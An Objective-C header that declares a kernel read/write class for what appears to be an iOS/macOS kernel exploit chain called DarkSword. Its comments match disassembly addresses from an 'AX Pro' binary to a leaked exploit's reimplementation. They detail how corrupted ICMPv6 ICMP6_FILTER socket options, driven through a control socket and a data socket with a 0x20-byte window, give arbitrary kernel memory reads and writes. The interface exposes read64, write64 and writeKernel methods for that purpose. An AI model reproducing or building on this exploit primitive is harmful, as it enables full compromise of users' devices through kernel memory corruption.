//
//  AXDarkswordKRW.h
//  AXPro
//
//  Kernel read/write channel driven through ICMPv6 socket options.
//
//  Two independent evidence sources agree on the shape:
//
//   A. the AX Pro 1.5.0 binary itself
//        0x1013e5cf4  read core: lock -> flock -> prepare(addr,0) -> getsockopt
//        0x1013e7030  write core: prepare(addr,1) -> setsockopt
//        0x1013ea234  "prepare": publishes {address, direction, size}
//        0x1013e5de4  level operand  = 0x3a
//        0x1013e5de8  option operand = 0x12
//        0x1013e6e60  long writes chunked at 0x20
//
//   B. opa334/darksword-kexploit (Objective-C reimplementation of DarkSword-RCE,
//      original leak: htimesnine/DarkSword-RCE)
//        0x3a == IPPROTO_ICMPV6, 0x12 == ICMP6_FILTER
//        setTargetKaddr():  setsockopt(controlSocket, IPPROTO_ICMPV6, ICMP6_FILTER,
//                                      &targetAddress, 0x20)
//        early_kread():     getsockopt(rwSocket,      IPPROTO_ICMPV6, ICMP6_FILTER,
//                                      buffer, &len)
//        early_kwrite64():  read 0x20 through rwSocket, patch 8 bytes, write back
//        window length:     EARLY_KRW_LENGTH = 0x20
//
//  Hence: TWO sockets (one to publish the address, one to move the data) and a
//  0x20-byte transaction window. The single-fd version is wrong, which is why this
//  class exposes both descriptors explicitly.
//
//  This class is only the transport. The kernel primitive that installs the
//  corrupted icmp6_filter belongs to the exploit component
//  (see AXDarkSwordExploit / docs/EXPLOIT.md).
//

#import <Foundation/Foundation.h>

NS_ASSUME_NONNULL_BEGIN

/// IPPROTO_ICMPV6 == 58 == 0x3a  (the sample's `w1` at 0x1013e5de4).
extern const int AXKRWSocketLevel;
/// ICMP6_FILTER == 18 == 0x12     (the sample's `w2` at 0x1013e5de8).
extern const int AXKRWSocketOption;
/// Transaction window: the exploit's EARLY_KRW_LENGTH, the sample's chunk size.
extern const size_t AXKRWWindow;

@interface AXDarkswordKRW : NSObject

/// Descriptor that carries the target address (setsockopt).
@property (nonatomic, readonly) int controlFD;
/// Descriptor that carries the payload (getsockopt / setsockopt).
@property (nonatomic, readonly) int rwFD;
@property (nonatomic, readonly) BOOL isReady;

/// Adopt the exploit's socket pair. Both must be ICMPv6 sockets created with
/// socket(AF_INET6, SOCK_DGRAM, IPPROTO_ICMPV6) and already leaked/patched by the
/// kernel primitive.
- (BOOL)adoptControlSocket:(int)controlFD rwSocket:(int)rwFD;

/// Convenience for the in-process case: create the pair itself. Returns NO when
/// the kernel primitive is not installed, because the sockets will simply fail to
/// answer the option exchange.
- (BOOL)openLocalPairWithError:(NSError **)error;

- (void)close;

// ---- core exchange -------------------------------------------------------
/// Publish the address that the next getsockopt/setsockopt refers to.
- (BOOL)setTargetKernelAddress:(uint64_t)address;
- (BOOL)readWindow:(void *)buffer size:(size_t)size;
- (BOOL)writeWindow:(const void *)buffer size:(size_t)size;

// ---- convenience ---------------------------------------------------------
- (BOOL)readKernel:(uint64_t)address into:(void *)buffer size:(size_t)size;
- (BOOL)writeKernel:(uint64_t)address from:(const void *)buffer size:(size_t)size;
- (uint64_t)read64:(uint64_t)address;
- (uint32_t)read32:(uint64_t)address;
- (BOOL)write64:(uint64_t)address value:(uint64_t)value;
- (BOOL)writeString:(const char *)string at:(uint64_t)address;

@end

NS_ASSUME_NONNULL_END
